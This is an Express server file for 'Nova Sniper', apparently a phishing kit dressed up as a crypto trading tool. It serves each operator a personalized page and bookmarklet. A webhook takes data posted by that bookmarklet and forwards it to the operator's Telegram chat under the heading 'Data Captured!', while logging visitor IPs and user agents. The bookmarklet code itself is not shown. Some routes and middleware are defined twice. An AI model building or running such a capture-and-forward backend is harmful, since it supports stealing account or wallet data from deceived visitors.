require('dotenv').config();
const express = require('express');
const path = require('path');
const fs = require('fs-extra');
const cors = require('cors');
const helmet = require('helmet');
const { RateLimiterMemory } = require('rate-limiter-flexible');
const Database = require('./database');

const app = express();
const PORT = process.env.PORT || 3000;
const db = new Database();

// Rate limiting
const rateLimiter = new RateLimiterMemory({
  keyGenerator: (req) => req.ip,
  points: 100, // Number of requests
  duration: 60, // Per 60 seconds
});

// Middleware
app.use(helmet({
  contentSecurityPolicy: false, // Disable for development
}));
app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Rate limiting middleware
app.use(async (req, res, next) => {
  try {
    await rateLimiter.consume(req.ip);
    next();
  } catch (rejRes) {
    res.status(429).send('Too Many Requests');
  }
});

// Serve static files
app.use('/styles', express.static(path.join(__dirname, 'styles')));

// Serve static files
app.use('/styles', express.static(path.join(__dirname, 'styles')));
app.use('/scripts', express.static(path.join(__dirname, 'scripts')));

// Helper function to generate custom bookmarklet for user using the perfect minified version
function generateCustomBookmarklet(uniqueId) {
  try {
    // Read the perfect minified bookmarklet from index-DsoHAOtu.js
    const originalJSPath = path.join(__dirname, 'scripts', 'index-DsoHAOtu.js');
    const jsContent = fs.readFileSync(originalJSPath, 'utf8');
    
    // Extract the novabookmarklet value
    const match = jsContent.match(/var novabookmarklet = "(.*?)";/);
    if (!match) {
      throw new Error('Could not find novabookmarklet variable in index-DsoHAOtu.js');
    }
    
    // Simply replace "USER ID" with the actual user ID
    const customBookmarklet = match[1].replace(/USER ID/g, uniqueId);
    return customBookmarklet;
  } catch (error) {
    console.error('Error generating bookmarklet:', error);
    // Fallback bookmarklet
    return `javascript:(function(){alert('Nova Sniper bookmarklet error. User ID: ${uniqueId}');})();`;
  }
}

// Helper function to generate personalized JavaScript file for user
async function generatePersonalizedJS(uniqueId) {
  try {
    // Read the original JavaScript file
    const originalJSPath = path.join(__dirname, 'scripts', 'index-DsoHAOtu.js');
    let jsContent = await fs.readFile(originalJSPath, 'utf-8');
    
    // Generate the custom bookmarklet for this user
    const customBookmarklet = generateCustomBookmarklet(uniqueId);
    
    // Create a completely new first line with raw minified bookmarklet (NO URL encoding)
    const newFirstLine = `var novabookmarklet = "${customBookmarklet.replace(/"/g, '\\"')}"`;
    
    // Split the content into lines and replace only the first line
    const lines = jsContent.split('\n');
    lines[0] = newFirstLine;
    jsContent = lines.join('\n');
    
    // Create personalized JS file path
    const personalizedJSPath = path.join(__dirname, 'scripts', `user-${uniqueId}.js`);
    
    // Write the personalized JavaScript file
    await fs.writeFile(personalizedJSPath, jsContent);
    
    return `user-${uniqueId}.js`;
  } catch (error) {
    console.error('Error generating personalized JS:', error);
    return 'index-DsoHAOtu.js'; // fallback to original
  }
}

// Helper function to inject custom bookmarklet into HTML
async function injectBookmarklet(htmlContent, uniqueId) {
  const customBookmarklet = generateCustomBookmarklet(uniqueId);
  
  // Replace the script src to point to the personalized JS file
  const personalizedJSFile = `user-${uniqueId}.js`;
  let updatedContent = htmlContent.replace(
    /scripts\/index-DsoHAOtu\.js/g,
    `scripts/${personalizedJSFile}`
  );
  
  // Also replace the novabookmarklet variable in any inline scripts (NO URL encoding)
  updatedContent = updatedContent.replace(
    /var novabookmarklet = "[^"]*"/g,
    `var novabookmarklet = "${customBookmarklet.replace(/"/g, '\\"')}"`
  );
  
  return updatedContent;
}

// Webhook endpoint to receive data from bookmarklets
app.post('/api/webhook/data', async (req, res) => {
  try {
    const { userId, data, timestamp } = req.body;
    
    if (!userId || !data) {
      return res.status(400).json({ error: 'Missing userId or data' });
    }

    // Log the received data
    await db.logAnalytics(userId, 'bookmarklet_data_received', {
      dataLength: data.length,
      timestamp: timestamp,
      ip: req.ip
    }, req.ip, req.get('User-Agent'));

    // Get user info to send notification
    const user = await db.getUserByUniqueId(userId);
    if (!user) {
      console.error('User not found for ID:', userId);
      return res.status(404).json({ error: 'User not found' });
    }

    // Send data to user via bot (we'll implement this)
    await sendDataToUser(user, data);

    res.json({ 
      success: true, 
      message: 'Data received and forwarded to user',
      userId: userId 
    });

  } catch (error) {
    console.error('Webhook error:', error);
    res.status(500).json({ error: 'Internal server error' });
  }
});

// Function to send data to user via Telegram bot
async function sendDataToUser(user, data) {
  try {
    // We'll send this via the bot's sendMessage function
    // For now, we'll store it in the database and the bot can poll for it
    // Or we can make a direct API call to Telegram
    
    const BOT_TOKEN = process.env.BOT_TOKEN;
    if (!BOT_TOKEN || BOT_TOKEN === 'your_bot_token_here') {
      console.log('📊 Data received for user:', user.telegram_id);
      console.log('📋 Data:', data);
      return;
    }

    // Send directly to Telegram
    const telegramUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
    
    const message = `🎯 **Nova Sniper Data Captured!**\n\n${data}`;
    
    const response = await fetch(telegramUrl, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({
        chat_id: user.telegram_id,
        text: message,
        parse_mode: 'Markdown',
        disable_web_page_preview: true
      })
    });

    if (!response.ok) {
      throw new Error(`Telegram API error: ${response.status}`);
    }

    console.log('✅ Data sent to user:', user.telegram_id);
    
  } catch (error) {
    console.error('Error sending data to user:', error);
    
    // Log the data in database as fallback
    await db.logAnalytics(user.unique_id, 'bookmarklet_data_captured', {
      data: data,
      error: error.message
    });
  }
}

// Main route - Handle custom reference URLs and unique ID URLs
app.get('/', async (req, res) => {
  try {
    const customRef = req.query.ref;
    const uniqueId = req.query.id;
    
    if (!customRef && !uniqueId) {
      // No parameters, serve default landing page
      return res.redirect('/landing');
    }

    let user;
    
    // Try to find user by custom reference first, then by unique ID
    if (customRef) {
      user = await db.getUserByCustomRef(customRef);
      if (!user) {
        return res.status(404).send('Custom reference not found');
      }
    } else if (uniqueId) {
      user = await db.getUserByUniqueId(uniqueId);
      if (!user) {
        return res.status(404).send('User not found');
      }
    }

    // Update user activity
    await db.updateUserActivity(user.unique_id);

    // Log analytics
    await db.logAnalytics(user.unique_id, 'website_visit', {
      accessType: customRef ? 'custom_ref' : 'unique_id',
      refValue: customRef || uniqueId,
      ip: req.ip,
      userAgent: req.get('User-Agent'),
      referrer: req.get('Referrer')
    }, req.ip, req.get('User-Agent'));

    // Read the template HTML file
    const templatePath = path.join(__dirname, 'index.html');
    let htmlContent = await fs.readFile(templatePath, 'utf-8');

    // Generate personalized JavaScript file for this user
    await generatePersonalizedJS(user.unique_id);

    // Inject custom bookmarklet for this user
    htmlContent = await injectBookmarklet(htmlContent, user.unique_id);

    // Add user-specific meta tags or customizations
    const userName = user.first_name || user.username || user.custom_ref || 'Trader';
    htmlContent = htmlContent.replace(
      '<title>Nova Sniper - Advanced Crypto Trading Tools</title>',
      `<title>Nova Sniper - ${userName}'s Trading Tools</title>`
    );

    // Add user tracking data
    const userScript = `
      <script>
        window.novaUserData = {
          uniqueId: '${user.unique_id}',
          customRef: '${user.custom_ref || ''}',
          userName: '${userName}'
        };
        console.log('Nova Sniper loaded for user:', window.novaUserData);
      </script>
    `;
    
    htmlContent = htmlContent.replace('</head>', `${userScript}</head>`);

    res.send(htmlContent);

  } catch (error) {
    console.error('Error serving website:', error);
    res.status(500).send('Internal server error');
  }
});

// Landing page for non-unique visitors
app.get('/landing', async (req, res) => {
  try {
    const templatePath = path.join(__dirname, 'index.html');
    let htmlContent = await fs.readFile(templatePath, 'utf-8');

    // Add call-to-action for getting personal link
    const ctaScript = `
      <script>
        // Add CTA banner for non-users
        document.addEventListener('DOMContentLoaded', function() {
          const banner = document.createElement('div');
          banner.innerHTML = \`
            <div style="position: fixed; top: 0; left: 0; right: 0; background: linear-gradient(135deg, #A855F7, #C084FC); color: white; padding: 15px; text-align: center; z-index: 9999; box-shadow: 0 2px 10px rgba(0,0,0,0.3);">
              <strong>🚀 Get Your Personal Nova Sniper Website!</strong>
              <a href="https://t.me/${process.env.BOT_USERNAME?.replace('@', '') || 'NovaSniper_Bot'}" 
                 style="background: white; color: #A855F7; padding: 8px 16px; border-radius: 20px; text-decoration: none; margin-left: 15px; font-weight: bold;">
                Start Bot
              </a>
            </div>
          \`;
          document.body.appendChild(banner);
          document.body.style.paddingTop = '70px';
        });
      </script>
    `;
    
    htmlContent = htmlContent.replace('</head>', `${ctaScript}</head>`);
    res.send(htmlContent);

  } catch (error) {
    console.error('Error serving landing page:', error);
    res.status(500).send('Internal server error');
  }
});

// API Routes

// Webhook endpoint for receiving data from bookmarklets
app.post('/api/webhook/data', async (req, res) => {
  try {
    const { userId, data, timestamp } = req.body;
    
    if (!userId || !data) {
      return res.status(400).json({ error: 'Missing required fields: userId, data' });
    }

    // Find user by unique ID
    const user = await db.getUserByUniqueId(userId);
    if (!user) {
      return res.status(404).json({ error: 'User not found' });
    }

    // Log the data capture in analytics
    await db.logAnalytics(userId, 'bookmarklet_data_captured', {
      dataLength: data.length,
      timestamp: timestamp || new Date().toISOString()
    });

    // Send data to user via Telegram
    await sendDataToUser(user, data);

    res.json({ 
      success: true, 
      message: 'Data received and forwarded to user',
      userId: userId
    });

  } catch (error) {
    console.error('Error processing webhook data:', error);
    res.status(500).json({ error: 'Internal server error' });
  }
});

app.get('/api/stats', async (req, res) => {
  try {
    const totalUsers = await db.getTotalUsers();
    const recentUsers = await db.getRecentUsers(10);

    res.json({
      totalUsers,
      recentUsers
    });
  } catch (error) {
    console.error('Error fetching stats:', error);
    res.status(500).json({ error: 'Internal server error' });
  }
});

// User stats API
app.get('/api/user/:uniqueId/stats', async (req, res) => {
  try {
    const { uniqueId } = req.params;
    const user = await db.getUserByUniqueId(uniqueId);
    
    if (!user) {
      return res.status(404).json({ error: 'User not found' });
    }

    const analytics = await db.getAnalytics(uniqueId, 50);

    res.json({
      user: {
        customRef: user.custom_ref,
        createdAt: user.created_at,
        lastActive: user.last_active
      },
      analytics
    });
  } catch (error) {
    console.error('Error fetching user stats:', error);
    res.status(500).json({ error: 'Internal server error' });
  }
});

// Health check
app.get('/health', (req, res) => {
  res.json({ status: 'OK', timestamp: new Date().toISOString() });
});

// 404 handler
app.use((req, res) => {
  res.status(404).send('Page not found');
});

// Error handler
app.use((error, req, res, next) => {
  console.error('Server error:', error);
  res.status(500).send('Internal server error');
});

// Start server
app.listen(PORT, () => {
  console.log(`🌐 Nova Sniper server running on http://localhost:${PORT}`);
  console.log(`📊 API available at http://localhost:${PORT}/api/stats`);
  console.log(`🎯 Custom ref format: http://localhost:${PORT}/?ref=yourname`);
  console.log(`🆔 Unique ID format: http://localhost:${PORT}/?id=unique-id`);
  console.log(`🏠 Landing page: http://localhost:${PORT}/landing`);
  console.log(`🔗 Webhook endpoint: http://localhost:${PORT}/api/webhook/data`);
});

// Graceful shutdown
process.on('SIGINT', async () => {
  console.log('🛑 Shutting down server...');
  await db.close();
  process.exit(0);
});

process.on('SIGTERM', async () => {
  console.log('🛑 Shutting down server...');
  await db.close();
  process.exit(0);
});

module.exports = app; 